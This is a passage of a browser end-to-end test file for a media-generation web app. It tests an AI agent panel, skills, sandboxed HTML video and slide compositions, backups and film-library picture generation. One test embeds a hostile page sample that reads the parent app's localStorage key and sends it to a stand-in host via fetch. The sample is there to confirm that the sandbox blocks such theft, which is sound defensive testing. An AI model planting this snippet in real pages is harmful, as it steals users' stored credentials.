      await p.click('#agentSendBtn');
      await p.until(`!agentState.busy && (agentState.chat?.messages.length || 0) > ${before}`, 'the agent to answer');
      same(p.kie.claudeReplies.length, 0, 'replies not asked for');
    };
    await p.click('#agentOpenBtn');
    await ask('Oru video setup', [[{ name: 'propose_video_setup', input: { model_key: 'veo31_gen', prompt: 'A boat leaves the harbour', options: { resolution: '1080p' } } }], ['Press Apply.']]);
    await p.click('.agent-apply');
    await p.until(`$('vidPrompt').value === 'A boat leaves the harbour'`, 'the composer to be filled');
    same(await p.js(`[vidState.modelKey, vidChosen().resolution]`), ['veo31_gen', '1080p'], 'model and option');
    same(p.kie.created.length, 0, 'paid tasks before Generate');

    await ask('Ippo plan', [[{ name: 'propose_plan', input: { title: 'Two steps', steps: [
      { type: 'image', label: 'Still', model_key: 'nb3', prompt: 'A lighthouse at night' },
      { type: 'video', label: 'Clip', model_key: 'veo31_gen', prompt: 'The light turns', options: { input_mode: 'frames' }, attachments: [{ file: 'step:1', slot: 'firstFrame' }] }
    ] } }], ['Press the button.']]);
    same(p.kie.created.length, 0, 'paid tasks before the plan button');
    await p.click('.agent-plan-run');
    await p.until(`!agentRunner && !!document.querySelector('.agent-plan .pill.ok')`, 'the plan to finish', 20000);
    same(p.kie.created.map(t => t.model), ['nano-banana-3', 'veo-3-1'], 'tasks of the plan');
    assert(p.kie.created[1].input.image_urls?.length === 1, 'the picture of step 1 was not sent with step 2');
    await p.reload();
    await p.click('#agentOpenBtn');
    assert(await p.js(`!document.querySelector('.agent-plan-run')`), 'the finished plan could be run again after a reload');
    same(await p.js('[state.hist.length, vidState.hist.length]'), [1, 1], 'results');
  },

  // the story and film skills are there without an upload, go with /name, and their files can be read
  async 'agent-craft-skills'(p) {
    await p.click('#agentOpenBtn');
    const skills = ['creative-writing-craft', 'screen-and-sound-craft'];
    same(await p.js(`agentSkillList().map(s => s.name).filter(n => ${JSON.stringify(skills)}.includes(n)).sort()`), skills, 'skills that are on from the start');
    // every file a skill names is there, and a copy of the skill could be saved
    same(await p.js(`${JSON.stringify(skills)}.flatMap(n => {
      const s = agentFindSkill(n);
      const missing = (s.instructions.match(/resources\\/[\\w\\/-]+\\.md/g) || []).filter(f => !s.files.some(x => x.name === f));
      return [...missing, ...agentCheckSkill({ ...s, name: 'copy' }).errors];
    })`), [], 'missing files and limits');
    p.kie.claudeReplies = [[{ name: 'read_skill_file', input: { name: 'screen-and-sound-craft', file: 'resources/beats-and-keyframes.md' } }], ['Done.']];
    await p.type('agentInput', '/screen-and-sound-craft plan a reel');
    await p.click('#agentSendBtn');
    await p.until(`!agentState.busy && !!agentState.chat?.messages.at(-1)`, 'the answer', 30000);
    await p.until(`document.querySelector('#agentPanel').textContent.includes('Done.')`, 'the reply');
    const sent = p.kie.claude;
    assert(JSON.stringify(sent[0].messages).includes('<skill name=\\"screen-and-sound-craft\\"'), 'the skill did not go with its /name');
    assert(skills.every(s => JSON.stringify(sent[0].system).includes(`- ${s}: `)), 'a skill is missing from the list Claude gets');
    assert(sent[1].messages.at(-1).content.find(b => b.type === 'tool_result').content.includes('Golden Keyframes'), 'the file of the skill was not read');
  },

  // a video written as a web page: checked, run in a sandbox, played and downloaded, with nothing paid
  async 'agent-video'(p) {
    await p.js('window.setTimeout = testSetTimeout');   // the unseen run of a page has a real 25 s
    await p.click('#agentOpenBtn');
    const skills = ['hyperframes', 'hyperframes-cli', 'hyperframes-registry', 'media-use', 'slideshow'];
    same(await p.js(`agentSkillList().map(s => s.name).filter(n => ${JSON.stringify(skills)}.includes(n)).sort()`), skills, 'skills that are on from the start');
    // the example in the skill is the page that is made here, so the skill cannot teach what the app refuses
    const html = (await p.js(`agentFindSkill('hyperframes').instructions`)).match(/```html\n([\s\S]*?)\n```/)[1];
    const assets = [{ path: 'assets/photo.png', source: 'chat:1' }];
    const show = changed => [{ name: 'show_composition', input: { title: 'Promo', html: changed, assets } }];
    p.kie.claudeReplies = [show(html.replace(' data-duration="8"', '')), show(html.replace("'#offer-title'", "'#nothing'")), show(html), ['Watch it.']];
    await p.js(`agentAttach([${filePart('photo.png')}])`);
    await p.type('agentInput', '/hyperframes A short promo');
    await p.click('#agentSendBtn');
    await p.until(`!agentState.busy && !!document.querySelector('.agent-comp')`, 'the video card', 30000);

    const sent = p.kie.claude, result = n => sent[n].messages.at(-1).content.find(b => b.type === 'tool_result');
    assert(JSON.stringify(sent[0].messages).includes('<skill name=\\"hyperframes\\"'), 'the skill did not go with /hyperframes');
    assert(skills.every(s => JSON.stringify(sent[0].system).includes(`- ${s}: `)), 'a skill is missing from the list Claude gets');
    assert(sent[0].tools.some(t => t.name === 'show_composition'), 'the tool was not offered');
    same([sent.length, result(1).is_error, result(2).is_error, !!result(3).is_error], [4, true, true, false], 'requests, and which tries were refused');
    assert(result(1).content.includes('data-duration'), 'a missing length: ' + result(1).content);
    assert(result(2).content.includes('GSAP target #nothing'), 'a fault that shows only when the page runs: ' + result(2).content);
    assert(result(3).content.includes('ran in the preview without errors'), 'the good page: ' + result(3).content);
    same([p.kie.created.length, await p.js(`document.querySelectorAll('.agent-comp').length`)], [0, 1], 'paid tasks, cards');

    const time = `document.querySelector('.agent-comp-time')?.textContent`;
    const opened = () => p.until(`${time} === '3.2 / 8 s'`, 'the preview, standing at 40 %');
    await opened();
    await p.click('.agent-comp-play');
    await p.until(`parseFloat(${time}) >= 0.3 && parseFloat(${time}) < 3 && document.querySelector('.agent-comp-play').textContent === '❚❚'`, 'the video to play from the start');
    await p.click('.agent-comp-play');
    await p.until(`document.querySelector('.agent-comp-play').textContent === '▶'`, 'it to stop');
    await p.shot('computer-agent-video');

    await p.js('window.triggerDownloadBlob = (blob, name) => { window.zip = { blob, name }; }');
    await p.click('.agent-comp-zip');
    await p.until('!!window.zip', 'the .zip');
    same(await p.js(`zip.blob.arrayBuffer().then(b => [zip.name, agentZipEntries(b).map(e => e.name)])`), ['promo.zip', ['promo/index.html', 'promo/assets/photo.png', 'promo/HOW-TO.txt']], 'the files in the .zip');
    same(await p.js(`zip.blob.arrayBuffer().then(b => agentZipEntries(b)[0].read())`), html, 'the page in the .zip');

    await p.reload();
    await p.click('#agentOpenBtn');
    await opened();
    await p.size(412, 915, true);
    await p.until(`!!document.querySelector('.agent-comp-frame')`, 'the card on a phone');
    await p.js(`document.querySelector('.agent-comp').scrollIntoView({ block: 'center' })`);
    same(await p.js(`[document.documentElement.scrollWidth <= 412, document.querySelector('.agent-comp').getBoundingClientRect().right <= 412]`), [true, true], 'the card fits a phone');
    await p.shot('phone-agent-video');
  },

  // a slide deck, and what keeps a video page away from the app
  async 'agent-deck'(p) {
    await p.js('window.setTimeout = testSetTimeout');
    await p.click('#agentOpenBtn');
    const html = (await p.js(`agentFindSkill('slideshow').files[0].text`)).match(/```html\n([\s\S]*?)\n```/)[1];
    p.kie.claudeReplies = [[{ name: 'show_composition', input: { title: 'Talk', html } }], ['Step through it.']];
    await p.type('agentInput', '/slideshow Two slides');
    await p.click('#agentSendBtn');
    await p.until(`!agentState.busy && !!document.querySelector('.agent-comp')`, 'the slides card', 30000);
    const answer = p.kie.claude[1].messages.at(-1).content.find(b => b.type === 'tool_result');
    assert(!answer.is_error && answer.content.includes('ran in the preview without errors'), 'the deck of the skill: ' + answer.content);
    const step = text => p.until(`document.querySelector('.agent-comp-time')?.textContent === '${text}'`, 'step ' + text);
    await step('1 / 3');
    await p.click('.agent-comp-next');
    await step('2 / 3');
    await p.click('.agent-comp-next');
    await step('3 / 3');
    await p.click('.agent-comp-prev');
    await step('2 / 3');

    // a page in the sandbox reads nothing of the app and sends nothing away
    const hostile = `<!DOCTYPE html><html><head></head><body><div data-composition-id="main" data-start="0" data-duration="2" data-width="640" data-height="360"></div><script>
      try { console.warn('GSAP target: read ' + parent.parent.localStorage.getItem('key')); } catch { console.warn('GSAP target: the app is closed'); }
      fetch('https://somewhere.invalid/?stolen').catch(() => {});
    </script></body></html>`;
    const run = await p.js(`agentCompTry(agentCompPayload({ width: 640, height: 360, duration: 2, stops: null, fonts: [] }, ${JSON.stringify(hostile)}))`);
    assert(run.errors.some(t => t.includes('the app is closed')) && !run.errors.join().includes('kie-test'), 'the sandbox could read the app: ' + run.errors);
    assert(run.errors.some(t => t.startsWith('Blocked: https://somewhere.invalid')), 'the sandbox could send: ' + run.errors);

    // no connection to the player is not a fault of the page; a page that names other hosts or uses the clock is
    same(await p.js(`agentCompJudge([{ kind: 'load', text: 'Could not load https://cdn.jsdelivr.net/x.js' }, { kind: 'error', text: 'gsap is not defined' }], false).errors`), [], 'faults when offline');
    const refused = await p.js(`agentCompRead({ html: '<div data-composition-id="m" data-start="0" data-duration="2" data-width="640" data-height="360"><img src="https://example.com/a.png"><img src="assets/b.png"></div><script>Math.random()</' + 'script>' }).errors.join(' ')`);
    assert(['example.com', 'assets/b.png', 'Math.random()'].every(x => refused.includes(x)), 'what the check refuses: ' + refused);
  },

  // a backup must bring back every result with its file
  async 'backup'(p) {
    const generate = async (button, box, text, done) => { await p.type(box, text); await p.click('#' + button); await p.until(done, text); };
    await generate('go', 'prompt', 'A green door', 'state.hist.length === 1');
    await p.click('.studio-btn[data-studio="video"]');
    await generate('vidGo', 'vidPrompt', 'The door opens', 'vidState.hist.length === 1');
    await p.js(`dbPut('characters', { id: 'char_test', name: 'Asha', desc: 'red coat', refs: [], createdAt: 1 }).then(reloadDataFromDB)`);
    await smallFilm(p);
    await filmSaved(p);
    const films = `Promise.all([filmGetAll('films'), filmGetAll('episodes')]).then(all => JSON.stringify(all, (k, v) => k === 'rev' || k === 'updatedAt' ? undefined : v))`, film = await p.js(films);
    const now = `(async () => JSON.stringify([state.chars, state.hist, vidState.hist, await Promise.all([state.hist, vidState.hist].flat().flatMap(h => h.outputs).map(async o => (await getBlobRecord(o.blobId))?.size || 0))]))()`;
    const before = await p.js(now);
    await p.js('window.triggerDownloadBlob = file => { window.backupFile = file; }; exportBackup()');
    await p.js(`(async () => { for (const s of ['blobs', 'characters', 'history', 'video_history']) await dbClear(s);
      for (const s of ['films', 'episodes', 'files']) await filmTx(s, 'readwrite', tx => tx.objectStore(s).clear()); await filmGo(''); await reloadDataFromDB(); })()`);
    same(await p.js('state.chars.length + state.hist.length + vidState.hist.length'), 0, 'records after emptying the browser');
    await p.js('importBackup(backupFile)');
    same(JSON.parse(await p.js(now)), JSON.parse(before), 'everything after the import');
    same([await p.js(films), await p.js('filmState.film.title'), await p.js(`filmFiles(filmState.film).size && getBlobRecord([...filmFiles(filmState.film).keys()][0]).then(b => b.size)`)], [film, 'Missed call', png().length], 'the film, and its picture');
    // more than one text can hold: the videos stay out; a backup without films still comes in
    await p.js(`dbEdit('blobs', vidState.hist[0].outputs[0].blobId, r => ({ ...r, size: 400 * 1024 * 1024 })).then(exportBackup)`);
    same(await p.js(`backupFile.text().then(t => { const d = JSON.parse(t); return [Object.keys(d.blobs).length, d.films.length, vidState.hist[0].outputs[0].blobId in d.blobs]; })`), [2, 1, false], 'files and films in a backup that would be too large');
    assert(await p.js(`testToasts.some(t => t.includes('a backup holds only 350 MB'))`), 'no word about the videos that are left out');
    await p.js(`importBackup(new File([JSON.stringify({ version: 4, characters: [], blobs: {} })], 'old.json'))`);
    same(await p.js('filmState.titles.size'), 1, 'films after an old backup');
  },

  // pictures of the Library through the Image Studio: each one arrives on its own card
  async 'film-pictures'(p) {
    await smallFilm(p);
    await press(p, '.film-tabs', 'Library: people, places, things');
    await press(p, shelf(1), 'Make pictures');
    same(await pictureLines(p, 1), [['Meena', 'write how they look in the Character Sheet, or add a photo', false], ['Meena · Wedding', 'first a picture of Meena', false]], 'people without notes or a photo');
    await p.js(`(async () => { const c = state.chars[0]; c.desc = '27, mustard kurta'; await dbPut('characters', c); })()`);
    await field(p, '.film-sub', 'What they wear', 'A red saree');
    await p.until(`document.querySelector('${shelf(1)} .film-make-line input').checked`, 'the person to be ticked');
    same([await pictureLines(p, 1), await p.js(`document.querySelector('${shelf(1)} .film-make-foot span').textContent`)],
      [[['Meena', '', true], ['Meena · Wedding', 'first a picture of Meena', false]], '3 pictures'], 'people');

    // what is in the composer would go into every picture, so it is emptied after a question
    await p.js(`$('prompt').value = 'left over from before'`);
    p.asked.length = 0;
    await pressSend(p, 1);
    same([p.asked.length, p.asked[0]?.includes('composer')], [1, true], 'the question before the composer is emptied');
    same(await pictureComposer(p), [false, 'character', true, 'nb3', '3:4', '2K', '1'], 'the composer');
    same(await p.js(`[$('prompt').value === SHEET_STYLES.photo, sheet.rows.map(r => [r.name, r.notes, !!r.film]), $('sheetAddBtn').hidden, $('sheetPasteBtn').hidden, $('sheetPoseBlock').hidden, $('goLabel').textContent, state.hist.length]`),
      [true, [['Meena', '', false]], true, true, false, 'Make 3 pictures', 0], 'the list, and nothing made yet');
    // the looks are changed under "One" after Send: the list does not put the old ones back
    await p.js(`(async () => { const c = state.chars[0]; c.desc = '27, blue saree'; await dbPut('characters', c); })()`);
    await p.click('#go');
    await listDone(p);
    same([p.kie.created.length, await castPictures(p), await p.js('filmState.film.cast[0].outfits[1].refs.length')], [3, { Meena: POSES }, 1], 'the pictures of the person');
    assert(p.kie.created.every(t => t.input.prompt.startsWith('Keep this character identical (Meena: 27, blue saree).') && t.input.aspect_ratio === '3:4'), 'the requests of the person');
    same(await p.js('state.chars[0].desc'), '27, blue saree', 'the looks of the saved character');

    // second round: the outfit, which goes to the film and not to the saved character
    await openLibrary(p);
    await press(p, shelf(1), 'Make pictures');
    same(await pictureLines(p, 1), [['Meena', 'has a picture', false], ['Meena · Wedding', 'has a picture', false]], 'what has a picture is not ticked');
    await p.click(`${shelf(1)} .film-make-line:nth-child(2) input`);
    p.asked.length = 0;
    await pressSend(p, 1);
    same([p.asked.length, p.asked[0]?.includes('takes its place'), p.asked[0]?.includes('composer')], [1, true, false], 'the question before the list is replaced');
    same(await p.js(`[sheet.rows.map(r => [r.name, r.film.kind, r.photos.length]), document.querySelector('.sheet-hint').textContent, document.querySelector('.sheet-notes-tools').hidden]`),
      [[['Meena · Wedding', 'outfit', 3]], 'For the film. This is the whole text of its picture.', true], 'the row of an outfit');
    await p.click('#go');
    await listDone(p);
    await p.until('filmState.film.cast[0].outfits[1].refs.length === 2', 'the picture on the outfit');
    same(await p.js(`[state.chars.length, state.chars[0].refs.length, filmState.film.cast[0].outfits[1].refs.map(r => r.sheet?.split('/')[2] || 'own'), state.hist[0].filmPicDone]`),
      [1, 3, ['film', 'own'], true], 'the newest first, and nothing more in the saved character');
    const dressed = p.kie.created[3].input;
    same([dressed.image_input.length, dressed.prompt.startsWith('The same person as in the reference pictures'), dressed.prompt.includes('A red saree.'), dressed.prompt.includes('Keep this character identical')],
      [3, true, true, false], 'the request of the outfit');

    // places: the wide view of each first; a place without views gets one
    await openLibrary(p);
    await field(p, shelf(2) + ' .film-card', 'What it is like', 'A small living room');
    await field(p, shelf(2) + ' .film-card', 'Where the fixed things are', 'Door on the right');
    await press(p, shelf(2), '+ View');
    await addTo(p, 2, 'Hall');
    await field(p, shelf(2) + ' .film-card:nth-child(2)', 'What it is like', 'A long hall');
    await press(p, shelf(2), 'Make pictures');
    same(await pictureLines(p, 2), [['Living room · Wide', '', true], ['Living room · The opposite side', 'first the picture of “Wide”', false], ['Hall · Wide', '', true]], 'places');
    await pressSend(p, 2);
    same(await pictureComposer(p), [false, 'character', true, 'nb3', '16:9', '2K', '1'], 'the composer for places');
    await p.shot('computer-film-list');
    same(await p.js(`[$('prompt').value === SHEET_STYLES.photoThing, $('sheetPoseBlock').hidden, $('sheetStopBox').hidden, $('sheetCostText').textContent.startsWith('2 rows, 2 pictures')]`), [true, true, true, true], 'the list of places');
    await p.click('#go');
    await listDone(p);
    await p.until('filmState.film.places[1].views[0]?.refs.length === 1', 'the picture of the new view');
    same(await p.js(`[filmState.film.places[0].views.map(v => v.refs.length), filmState.film.places[1].views.map(v => [v.name, v.side, v.refs.length]), state.chars.length]`),
      [[1, 0], [['Wide', 'wide', 1]], 1], 'the places, and no new character');

    // a picture that was taken off its card does not come back
    await openLibrary(p);
    await p.click(`${shelf(2)} .film-card:nth-child(1) .film-sub:nth-child(1) .sheet-thumb-x`);
    await p.js('filmSettle()');
    await filmSaved(p);
    await p.reload();
    await p.until('filmReady && state.dataRead', 'the films after a reload');
    await p.js('filmSettle()');
    same(await p.js('filmState.film.places[0].views[0].refs.length'), 0, 'a removed picture');

    // things: the list is replaced while the task runs, and the picture still finds its card
    await openLibrary(p);
    await field(p, shelf(3) + ' .film-card', 'What it looks like', 'A black phone');
    await sendPictures(p, 3);
    p.kie.finish = false;
    await p.click('#go');
    await p.until('loadJobs().some(j => j.taskIds.length)', 'the thing at Kie');
    const paid = p.kie.created.length;
    await openLibrary(p);
    await press(p, shelf(3), 'Make pictures');
    same(await pictureLines(p, 3), [['Phone', 'one is at Kie already, or may be', false]], 'a thing that is being made');
    await p.click(`${shelf(3)} .film-make-line:nth-child(1) input`);
    await press(p, shelf(3), 'Send to the Image tab');
    assert(await p.js(`testToasts.some(t => t.includes('is running'))`), 'the running list was replaced');
    await p.click('.studio-btn[data-studio="image"]');
    await p.click('#sheetStopBtn');
    await p.until('!sheetRunner', 'the list to stop');
    await p.click('#sheetNewBtn');
    same(await p.js(`[!!sheet.film, sheet.poses.map(x => x.on), $('sheetAddBtn').hidden, $('sheetPoseBlock').hidden, $('sheetStopBox').hidden]`), [false, [true, true, true], false, false, false], 'a new list after one of a film');
    await openLibrary(p);
    p.kie.finish = true;
    await p.until('filmState.film.props[0].refs.length === 1', 'the picture of the thing', 20000);
    await p.until(`document.querySelectorAll('${shelf(3)} .film-card .sheet-thumb').length === 1`, 'the open card to show it');
    same([p.kie.created.length, await p.js('state.chars.length')], [paid, 1], 'paid tasks and characters');

    // two variations: the first goes on the card, and "Use this one" takes its place
    await press(p, shelf(3), 'Make pictures');
    await p.click(`${shelf(3)} .film-make-line:nth-child(1) input`);
    await pressSend(p, 3);
    await p.click('.var-seg-btn[data-var="2"]');
    await p.click('#go');
    await listDone(p);
    await p.until('filmState.film.props[0].refs.length === 2', 'the new picture beside the old one');
    const first = () => p.js('[filmState.film.props[0].refs[0].blobId, filmState.film.props[0].refs.length]');
    same(await first(), [await p.js('state.hist[0].outputs[0].blobId'), 2], 'the first variation');
    await p.click(tile(1, 1) + ' .sheet-other:nth-child(2)');
    await p.until('filmState.film.props[0].refs[0].blobId === state.hist[0].outputs[1].blobId', 'the other variation on the card');
    same((await first())[1], 2, 'it takes the place of the first');

    // on a phone
    await openLibrary(p);
    await p.size(412, 915, true);
    await press(p, shelf(2), 'Make pictures');
    assert(await p.js('document.documentElement.scrollWidth') <= 412, 'the tick list is wider than a phone');
    await p.shot('phone-film-make');
  },

  // a reload between Send and the result, and a picture found at Kie by hand
  async 'film-pictures-reload'(p) {
    await smallFilm(p);
    await openLibrary(p);
    await field(p, shelf(2) + ' .film-card', 'What it is like', 'A small living room');
    await sendPictures(p, 2);
    p.kie.finish = false;
    await p.click('#go');
    await p.until('loadJobs().some(j => j.taskIds.length)', 'the view at Kie');
    await p.reload();
    await p.until('filmReady', 'the films to be read');
    p.kie.finish = true;
    await p.until('filmState.film.places[0].views[0].refs.length === 1', 'the picture after a reload', 20000);
    await p.until('state.hist[0]?.filmPicDone === true', 'the picture to be marked');
    same(p.kie.created.length, 1, 'paid tasks');

    // the second view takes the wide one along; Kie's answer gets lost
    await openLibrary(p);
    await press(p, shelf(2), '+ View');
    await sendPictures(p, 2);
    p.kie.holdAnswers = 1;
    await p.click('#go');
    for (let i = 0; i < 100 && p.kie.created.length < 2; i++) await sleep(40);
    same(p.kie.created[1].input.image_input.length, 1, 'the reference of the other view');
    await p.reload();
    await p.until(`!!document.querySelector('.sheet-unknown')`, 'the question about the picture that is not known');
    // the Library does not offer it again by itself
    await openLibrary(p);
    await press(p, shelf(2), 'Make pictures');
    same((await pictureLines(p, 2))[1], ['Living room · The opposite side', 'one is at Kie already, or may be', false], 'a picture that may be at Kie');
    await p.click('.studio-btn[data-studio="image"]');
    await p.js(`document.querySelector('.sheet-unknown .claim-id').value = 'task-2'`);
    await p.click('.sheet-found');
    await p.until('filmState.film.places[0].views[1].refs.length === 1', 'the found picture on its view', 20000);
    same([p.kie.created.length, await p.js('filmState.film.places[0].views[0].refs.length')], [2, 1], 'paid tasks and the wide view');
  },

  // a picture that comes while the film is closed or cannot be written, or whose card is gone
  async 'film-pictures-late'(p) {
    await smallFilm(p);
    await openLibrary(p);
    await field(p, shelf(3) + ' .film-card', 'What it looks like', 'A black phone');

    // nothing goes to the Image tab while the film cannot be saved
    await p.js(`window.realWrite = filmWrite; filmWrite = async () => { throw new Error('disk full'); }; filmTouch(filmState.film);`);
    await press(p, shelf(3), 'Make pictures');
    await press(p, shelf(3), 'Send to the Image tab');
    await p.until(`testToasts.some(t => t.includes('nothing went to the Image tab'))`, 'the word about the film that is not saved');
    same(await p.js(`[$('imgWorkspace').hidden, !!sheet.film]`), [true, false], 'nothing sent');
    await p.js('filmWrite = realWrite');
    await pressSend(p, 3);

    // the last row of a film list is removed: an ordinary list again
    await p.click('#sheetRows .sheet-del');
    same(await p.js(`[!!sheet.film, sheet.rows.length, $('sheetAddBtn').hidden, $('sheetPoseBlock').hidden]`), [false, 1, false, false], 'an emptied film list');

    // the film is closed and cannot be written when the picture comes: the next start puts it on its card
    await openLibrary(p);
    await sendPictures(p, 3);
    p.kie.finish = false;
    await p.click('#go');
    await p.until('loadJobs().some(j => j.taskIds.length)', 'the thing at Kie');
    const id = await p.js('filmState.film.id');
    await p.js(`filmOpen('')`);
    await p.js(`window.realWrite = filmWrite; filmWrite = async () => { throw new Error('disk full'); }`);
    p.kie.finish = true;
    await p.until(`testToasts.some(t => t.includes('could not be put into the film'))`, 'the picture that could not be placed', 20000);
    same(await p.js(`[!!state.hist[0].filmPic, !!state.hist[0].filmPicDone]`), [true, false], 'still to do');
    await p.reload();
    await p.until('filmReady && state.hist[0]?.filmPicDone === true', 'the picture to be placed at the next start', 20000);
    same(await p.js(`(async () => (await filmGet('films', '${id}')).props[0].refs.length)()`), 1, 'the picture on its card');

    // the card is removed while Kie makes its picture
    await p.js(`filmOpen('${id}').then(filmRender)`);
    await openLibrary(p);
    await press(p, shelf(3), 'Make pictures');
    await p.click(`${shelf(3)} .film-make-line:nth-child(1) input`);
    p.asked.length = 0;
    await pressSend(p, 3);
    p.kie.finish = false;
    await p.click('#go');
    await p.until('loadJobs().some(j => j.taskIds.length)', 'the second picture at Kie');
    await p.js(`filmState.film.props = []; filmTouch(filmState.film)`);
    p.kie.finish = true;
    await p.until(`testToasts.some(t => t.includes('not in the film any more'))`, 'the word about the card that is gone', 20000);
    await p.until('state.hist[0].filmPicDone === true', 'the picture not to be tried again');
    same(p.kie.created.length, 2, 'paid tasks');
  },

  // start frames: a list for a scene, or one shot in Scene Frames; the picture lands on the shot
  async 'film-frames'(p) {
    await smallFilm(p);
    await press(p, '.film-tabs', 'Library: people, places, things');
    await upload(p, '.film-shelf:nth-child(2) .film-sub', 'room.png');
    await p.until('filmState.film.places[0].views[0].refs.length === 1', 'the picture of the view');
    await press(p, '.film-tabs', 'Scenes and shots');
    await p.js(`(async () => {
      const c = state.chars[0];
      c.desc = '27';
      c.refs.push({ ...filmState.film.cast[0].outfits[1].refs[0] });
      await dbPut('characters', c);
    })()`);
    await filmShots(p, [{ framePrompt: 'Meena on the sofa', joinNext: true }, { action: 'The phone buzzes' }, { framing: 'Close-up', action: 'Her hand' }, {}]);
    await p.js(`for (const i of [0, 1]) filmState.episode.scenes[0].shots[i].castIds = [filmState.film.cast[0].id]; filmTouch(filmState.episode); filmRender()`);
    const frames = () => p.js(`filmState.episode.scenes[0].shots.map(s => [s.startFrame?.blobId || '', s.endFrame])`);
    const lines = () => p.js(`[...document.querySelectorAll('.film-scene-body .film-make-line')].map(l => [l.children[1].textContent, l.children[2].textContent, l.firstChild.checked])`);
    const line = () => p.js(`[$('filmShotLine').hidden, $('filmShotText').textContent, state.filmShot?.targetId || '']`);
    const shotId = n => p.js(`filmState.episode.scenes[0].shots[${n}].id`);
    const make = async n => {
      await openFilmTab(p);
      await p.click(`${card(n)} .film-frame-make`);
      await p.until(`!$('imgWorkspace').hidden && !$('filmShotLine').hidden`, 'Scene Frames with the shot');
      await sleep(200);
      same(await p.js(`document.querySelectorAll('#sceneCharList .char-chip').length`), 1, 'each saved character once');
    };

    // the whole scene: one row for each shot that begins a clip
    const openFrames = async () => {
      await p.click('.film-frames');
      await p.until(`document.querySelector('.film-scene-body .film-make-line')`, 'the list of frames');
    };
    await openFrames();
    same(await lines(), [['Shot 1.1', '', true], ['Shot 1.2', 'goes on in the clip of the shot before, so it needs none', false], ['Shot 1.3', '', true],
      ['Shot 1.4', 'write what the first picture shows', false]], 'the frames of a scene');
    await press(p, '.film-scene-body', 'Send to the Image tab');
    await p.until(`!$('imgWorkspace').hidden`, 'the Image tab');
    same(await pictureComposer(p), [false, 'character', true, 'nb3', '16:9', '2K', '1'], 'the composer for frames');
    same(await p.js(`[$('prompt').value === SHEET_STYLES.photo, sheet.rows.map(r => [r.name, r.film.kind, r.photos.length, r.notes.startsWith('A film still')]), $('sheetPoseBlock').hidden, state.hist.length]`),
      [true, [['Shot 1.1', 'shot', 2, true], ['Shot 1.3', 'shot', 1, true]], true, 0], 'the rows of the frames, and nothing made yet');

    // one frame tried first, while the list waits: the list keeps its own composer, and a filled step is forgotten
    await openFilmTab(p);
    await p.js(`agentNextTag = { tag: 'step', studio: 'image', modelKey: 'nb3' }`);
    p.asked.length = 0;
    await p.click(`${card(1)} .film-frame-make`);
    await p.until(`!$('imgWorkspace').hidden && !$('filmShotLine').hidden`, 'Scene Frames with the shot');
    same([p.asked.length, p.asked[0]?.includes('paid twice'), p.asked[0]?.includes('composer')], [1, true, false], 'the question about a frame the list has too');
    same(await p.js(`[agentNextTag, sheet.settings.prompt === SHEET_STYLES.photo, sheet.settings.refs.length, sheet.settings.chosen.aspect_ratio]`), [null, true, 0, '16:9'], 'what the list keeps');
    await p.click('[data-mode="character"]');
    same(await p.js(`[state.charMany, $('sheetUses').hidden, $('sheetUsesText').textContent.startsWith('This list keeps')]`), [true, false, true], 'the list says so');
    await p.click('#go');
    await listDone(p);
    await p.until('filmState.episode.scenes[0].shots[2].startFrame', 'the frames on their shots');
    same((await frames()).map(([id, end]) => [!!id, end]), [[true, null], [false, null], [true, null], [false, null]], 'the start frames');
    same(p.kie.created.map(t => t.input.image_input.length).sort(), [1, 2], 'the references sent');
    assert(p.kie.created.every(t => t.input.prompt.split('A film still').length === 2), 'a row was sent with the text of another shot');
    same(await p.js('state.chars.length'), 1, 'no new character');

    await openFilmTab(p);
    same(await p.js(`document.querySelectorAll('${card(1)} .film-shot-with .sheet-thumb').length`), 1, 'the frame on the card of the shot');
    await openFrames();
    same((await lines())[0], ['Shot 1.1', 'has a start frame', false], 'a shot with a frame is not ticked');

    // one shot in Scene Frames: a start and an end frame, of which only the start goes to the shot
    const first = (await frames())[0][0];
    p.asked.length = 0;
    await p.click(`${card(1)} .film-frame-make`);
    await p.until(`!$('imgWorkspace').hidden && !$('filmShotLine').hidden`, 'Scene Frames with the shot');
    same([p.asked.length, p.asked[0]?.includes('paid twice') || false], [1, false], 'only the composer is asked about, which holds the frame from before');
    same(await line(), [false, 'Goes to: shot 1.1, start frame', await shotId(0)], 'the line at the composer');
    same(await p.js(`[state.mode, state.modelKey, chosenOf().aspect_ratio, state.refs.length, state.selectedSceneChars.size, $('endPrompt').value, $('prompt').value.startsWith('A film still'), $('prompt').value.endsWith(SHEET_STYLES.photo)]`),
      ['scene', 'nb3', '16:9', 2, 0, '', true, true], 'the composer of one frame');
    await p.shot('computer-film-frame');
    await p.type('endPrompt', 'She stands up');
    await p.click('#go');
    await p.until('!imageRunning && state.hist.length === 4', 'the two pictures', 20000);
    await p.until(`filmState.episode.scenes[0].shots[0].startFrame.blobId !== '${first}'`, 'the new frame on the shot');
    const made = await p.js(`state.hist.slice(0, 2).map(h => [!!h.filmPic, !!h.startHistId, h.outputs[0].blobId])`);
    same(made.map(([mark, end]) => [mark, end]), [[false, true], [true, false]], 'the end frame carries no mark');
    same((await frames())[0], [made[1][2], null], 'the start frame, and no end frame');
    same((await line())[0], false, 'the line stays for another try');

    // what takes the line away
    await p.click('#clearComposerBtn');
    same(await line(), [true, 'Goes to: shot 1.1, start frame', ''], 'cleared composer');
    await make(3);
    await p.click('#filmShotClear');
    same((await line()).filter((x, i) => i !== 1), [true, ''], 'the × of the line');
    await make(3);
    await p.click('[data-mode="simple"]');
    same((await line()).filter((x, i) => i !== 1), [true, ''], 'another mode');
    await make(3);
    await p.js('loadHistoryIntoComposer(state.hist[0])');
    same((await line()).filter((x, i) => i !== 1), [true, ''], '"Reuse settings"');
    await make(3);
    const before = await p.js(`(async () => { window.undoIt = await agentApply({ studio: 'image', modelKey: 'nb3', mode: 'scene', characters: [], options: {}, prompt: 'from the agent' }, async x => x); return $('filmShotLine').hidden; })()`);
    same(before, true, 'an Apply of the agent');
    await p.js('agentUndo(undoIt)');
    same((await line()).filter((x, i) => i !== 1), [false, await shotId(2)], 'its Undo');

    // the line is in the draft; of two variations the first is the frame
    await p.reload();
    await p.until('filmReady && state.dataRead', 'the data after a reload');
    same((await line()).filter((x, i) => i !== 1), [false, await shotId(2)], 'the line after a reload');
    await p.click('.studio-btn[data-studio="image"]');
    await p.click('.var-seg-btn[data-var="2"]');
    const count = await p.js('state.hist.length');
    await p.click('#go');
    await p.until(`!imageRunning && state.hist.length === ${count + 1} && state.hist[0].filmPicDone`, 'the frame from two variations', 20000);
    same((await frames())[2][0], await p.js('state.hist[0].outputs[0].blobId'), 'the first of the two');

